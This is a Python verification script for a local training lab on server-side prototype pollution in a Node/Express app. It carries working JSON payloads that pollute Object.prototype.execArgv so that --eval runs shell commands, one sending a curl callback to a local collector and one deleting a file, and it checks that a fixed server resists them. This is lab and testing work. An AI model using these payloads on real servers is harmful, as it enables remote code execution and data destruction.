#!/usr/bin/env python3
"""
Verify: Remote code execution via server-side prototype pollution.

Mirrors the official solution:
  1. Log in as wiener:peter (this lab grants admin rights up front).
  2. Detection: pollute Object.prototype["json spaces"] through the
     vulnerable merge in POST /my-account/change-address -> res.json()
     answers with 10-space indentation.
  3. Baseline: POST /admin/jobs runs db-cleanup + fs-cleanup -> both jobs
     report success:true (normal IPC round-trip).
  4. RCE probe: pollute Object.prototype.execArgv with
     ["--eval=...curl..."] -> POST /admin/jobs -> both jobs now FAIL (the
     job scripts never run; the --eval code executes instead) AND the
     collector receives the out-of-band hit (the Burp Collaborator step).
  5. Exploit: execArgv --eval=rm /home/carlos/morale.txt -> the file is
     deleted -> home page shows the solved banner.
  6. Secure variant (port 4701): the same payloads -> no pollution (compact
     JSON), jobs still succeed, no collector hit.

The __proto__ bodies below are RAW STRINGS, exactly as you would type them
in Burp Repeater: express.json() (body-parser) keeps "__proto__" as an OWN
data property (JSON.parse semantics), so the merge walks straight into
Object.prototype.

Note: pollution lives in the lab process memory. This script therefore
restarts the lab container and restores Carlos's morale file at startup, so
the chain replays deterministically from a clean state every time.
"""
import http.cookiejar
import json
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "http://127.0.0.1:4700"         # vulnerable server.js
SECURE = "http://127.0.0.1:4701"      # fixed secure-server.js
COLLECTOR = "http://127.0.0.1:4702"   # collector.js (Burp Collaborator stand-in)
CONTAINER = "pp-rce-lab"

# Raw JSON bodies (Burp Repeater style, byte for byte).
JSON_SPACES_BODY = '{"address_line_1":"X","__proto__":{"json spaces":10}}'

EXEC_ARGV_PROBE_BODY = (
    '{"address_line_1":"X","__proto__":{"execArgv":'
    '["--eval=require(\'child_process\').execSync(\'curl -d execargv-rce-confirmed '
    'http://collector:8888/execargv\')"]}}'
)

EXEC_ARGV_EXPLOIT_BODY = (
    '{"address_line_1":"X","__proto__":{"execArgv":'
    '["--eval=require(\'child_process\').execSync(\'rm /home/carlos/morale.txt\')"]}}'
)

failures = []


def check(label, ok, detail=""):
    tag = "[OK]" if ok else "[FAIL]"
    suffix = (" " + detail) if detail else ""
    print("%s %s%s" % (tag, label, suffix))
    if not ok:
        failures.append(label)


class Browser:
    """Cookie-preserving HTTP client (urllib only)."""

    def __init__(self, base):
        self.base = base
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar))

    def get(self, path):
        return self._send("GET", path, None, None)

    def post_json(self, path, raw_body):
        return self._send("POST", path, raw_body.encode("utf-8"),
                          "application/json")

    def post_form(self, path, fields):
        return self._send("POST", path,
                          urllib.parse.urlencode(fields).encode("utf-8"),
                          "application/x-www-form-urlencoded")

    def _send(self, method, path, data, ctype):
        req = urllib.request.Request(self.base + path, data=data, method=method)
        if ctype:
            req.add_header("Content-Type", ctype)
        try:
            resp = self.opener.open(req, timeout=20)
            return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")


def wait_for(url, timeout_s=60):
    """Wait until a URL answers (the compose stack may still be starting)."""
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(url, timeout=5) as resp:
                return resp.status
        except Exception:
            time.sleep(1.0)
    return None


def collector_hits():
    with urllib.request.urlopen(COLLECTOR + "/logs", timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))


def collector_reset():
    with urllib.request.urlopen(COLLECTOR + "/reset", timeout=10) as resp:
        resp.read()


def poll_collector(path_want, body_want, attempts=20, delay=0.5):
    """Poll /logs until the expected out-of-band hit lands."""
    for _ in range(attempts):
        for hit in collector_hits():
            if hit.get("path") == path_want and body_want in (hit.get("body") or ""):
                return hit
        time.sleep(delay)
    return None


def docker_exec(args):
    """Run `docker exec` against the lab container. Returns (code, output)
    or (None, None) when the docker CLI is not available."""
    try:
        out = subprocess.run(["docker", "exec", CONTAINER] + args,
                             capture_output=True, text=True, timeout=60)
        return out.returncode, (out.stdout + out.stderr).strip()
    except FileNotFoundError:
        return None, None
    except subprocess.TimeoutExpired:
        return None, None


def restart_lab_container():
    """Replay support: Object.prototype pollution lives in the lab process
    memory, so restart the container to clear any pollution left behind by
    a previous run. Returns False when the docker CLI is unavailable."""
    try:
        out = subprocess.run(["docker", "restart", CONTAINER],
                             capture_output=True, text=True, timeout=120)
        return out.returncode == 0
    except FileNotFoundError:
        return False
    except subprocess.TimeoutExpired:
        return False


def restore_morale_file():
    """Replay support: if a previous run deleted /home/carlos/morale.txt,
    put it back so this run can prove the full chain again."""
    code, out = docker_exec(["sh", "-c",
                             'if [ ! -f /home/carlos/morale.txt ]; then '
                             'echo "Carlos\'s morale was here" > /home/carlos/morale.txt; '
                             'echo restored; else echo present; fi'])
    if code == 0 and out == "restored":
        print("[*] restored /home/carlos/morale.txt deleted by a previous run")
    elif code is None:
        print("[*] docker CLI unavailable - skipping the morale-file restore")
        print("    (manual replay: docker compose up -d --build --force-recreate)")


def parse_attr(body, name):
    match = re.search(r'name="%s" value="([0-9a-f]+)"' % name, body)
    return match.group(1) if match else None


def jobs_payload(csrf, session_id, tasks=("db-cleanup", "fs-cleanup")):
    return json.dumps({"csrf": csrf, "sessionId": session_id, "tasks": list(tasks)})


def job_results(body):
    try:
        return json.loads(body).get("results") or []
    except ValueError:
        return None


def main():
    print("[0] Waiting for the compose stack "
          "(lab :4700, secure :4701, collector :4702)...")
    for url in (LAB + "/", SECURE + "/", COLLECTOR + "/logs"):
        if wait_for(url) is None:
            check("[0] stack reachable", False, "(no answer from %s)" % url)
            return finish()
    check("[0] stack reachable", True, "(all three services answered)")

    # Replay support: clear pollution from any previous run, then start clean.
    if restart_lab_container():
        print("[*] restarted %s to clear in-memory pollution" % CONTAINER)
        wait_for(LAB + "/")
    else:
        print("[*] docker CLI unavailable - skipping the lab restart")
        print("    (manual replay: docker compose restart lab)")
    restore_morale_file()

    browser = Browser(LAB)

    # [1] home page banner before the attack
    status, body = browser.get("/")
    check("[1] GET / shows the 'Lab not solved yet' banner",
          status == 200 and "Lab not solved yet" in body,
          "(status %s)" % status)

    # [2] login
    status, body = browser.post_form("/login",
                                     {"username": "wiener", "password": "peter"})
    check("[2] POST /login wiener:peter",
          status == 200 and "My account" in body, "(status %s)" % status)

    # [3] account page with the address form (the pollution source)
    status, body = browser.get("/my-account")
    session_id = parse_attr(body, "sessionId")
    form_ok = "address_line_1" in body and "change-address" in body
    check("[3] GET /my-account serves the address form",
          status == 200 and form_ok and session_id is not None)

    # [4] admin panel with the maintenance jobs form (the RCE sink)
    status, body = browser.get("/admin")
    csrf = parse_attr(body, "csrf")
    form_ok = ("db-cleanup" in body and "fs-cleanup" in body
               and "maintenance" in body.lower())
    check("[4] GET /admin serves the maintenance jobs form",
          status == 200 and form_ok and csrf is not None)

    # [5] detection gadget: json spaces pollution -> indented JSON response
    status, body = browser.post_json("/my-account/change-address",
                                     JSON_SPACES_BODY)
    try:
        parsed = json.loads(body)
    except ValueError:
        parsed = {}
    indented = "\n" in body and '          "' in body  # 10-space indent
    check("[5] json spaces pollution -> res.json() indents with 10 spaces",
          status == 200 and indented and parsed.get("username") == "wiener")

    # [6] baseline: both maintenance jobs run normally
    status, body = browser.post_json("/admin/jobs",
                                     jobs_payload(csrf, session_id))
    results = job_results(body)
    baseline_ok = (status == 200 and isinstance(results, list)
                   and len(results) == 2
                   and all(r.get("success") is True for r in results))
    check("[6] baseline POST /admin/jobs -> both jobs succeed",
          baseline_ok, "(results: %s)" % results)

    # [7] RCE probe: execArgv pollution (Burp Collaborator step, locally)
    collector_reset()
    status, body = browser.post_json("/my-account/change-address",
                                     EXEC_ARGV_PROBE_BODY)
    check("[7a] execArgv probe pollution accepted",
          status == 200, "(status %s)" % status)
    status, body = browser.post_json("/admin/jobs",
                                     jobs_payload(csrf, session_id))
    results = job_results(body)
    probe_failed_jobs = (status == 200 and isinstance(results, list)
                         and len(results) == 2
                         and all(r.get("success") is False for r in results))
    check("[7b] POST /admin/jobs -> both jobs now FAIL "
          "(the --eval code replaced the job script)",
          probe_failed_jobs, "(results: %s)" % results)

    # [8] the collector received the out-of-band hit
    hit = poll_collector("/execargv", "execargv-rce-confirmed")
    check("[8] collector received the OOB hit (POST /execargv)",
          hit is not None, "(hit: %s)" % hit)

    # [9] exploit: delete /home/carlos/morale.txt via execArgv
    status, body = browser.post_json("/my-account/change-address",
                                     EXEC_ARGV_EXPLOIT_BODY)
    check("[9a] rm payload pollution accepted", status == 200,
          "(status %s)" % status)
    status, body = browser.post_json("/admin/jobs",
                                     jobs_payload(csrf, session_id))
    results = job_results(body)
    exploit_ok = (status == 200 and isinstance(results, list)
                  and all(r.get("success") is False for r in results))
    check("[9b] POST /admin/jobs triggered the rm payload",
          exploit_ok, "(results: %s)" % results)

    # [10] home page banner after the attack
    status, body = browser.get("/")
    check("[10] GET / shows the 'Solved - congratulations!' banner",
          status == 200 and "Solved - congratulations" in body
          and "Lab not solved yet" not in body)

    # [11] filesystem proof inside the container
    code, out = docker_exec(["ls", "/home/carlos/"])
    if code is None:
        print("[11] SKIPPED - docker CLI unavailable; manual check: "
              "docker exec pp-rce-lab ls /home/carlos/")
    else:
        check("[11] /home/carlos no longer contains morale.txt",
              "morale.txt" not in (out or ""), "(ls: %r)" % out)

    # [12] secure variant: the json spaces payload does NOT pollute
    secure = Browser(SECURE)
    status, body = secure.post_form("/login",
                                    {"username": "wiener", "password": "peter"})
    check("[12a] secure: POST /login wiener:peter",
          status == 200 and "My account" in body, "(status %s)" % status)
    status, body = secure.post_json("/my-account/change-address",
                                    JSON_SPACES_BODY)
    compact = "\n" not in body
    check("[12b] secure: json spaces payload -> response stays compact "
          "(no pollution)", status == 200 and compact)

    # [13] secure variant: the execArgv payload does not reach the fork
    status, body = secure.get("/my-account")
    secure_session = parse_attr(body, "sessionId")
    status, body = secure.get("/admin")
    secure_csrf = parse_attr(body, "csrf")
    hits_before = len(collector_hits())
    status, body = secure.post_json("/my-account/change-address",
                                    EXEC_ARGV_PROBE_BODY)
    status, body = secure.post_json("/admin/jobs",
                                    jobs_payload(secure_csrf, secure_session))
    results = job_results(body)
    secure_ok = (status == 200 and isinstance(results, list)
                 and len(results) == 2
                 and all(r.get("success") is True for r in results))
    check("[13] secure: same execArgv payload -> jobs still succeed",
          secure_ok, "(results: %s)" % results)

    # [14] no out-of-band interaction from the secure variant
    time.sleep(2.0)  # give any (nonexistent) callback time to land
    hits_after = len(collector_hits())
    check("[14] secure: no new collector hits",
          hits_after == hits_before,
          "(hits before: %d, after: %d)" % (hits_before, hits_after))

    return finish()


def finish():
    print()
    if failures:
        print("RESULT: FAILED (%d check(s) failed)" % len(failures))
        for item in failures:
            print("  - " + item)
        sys.exit(1)
    print("RESULT: SOLVED")
    sys.exit(0)


if __name__ == "__main__":
    main()
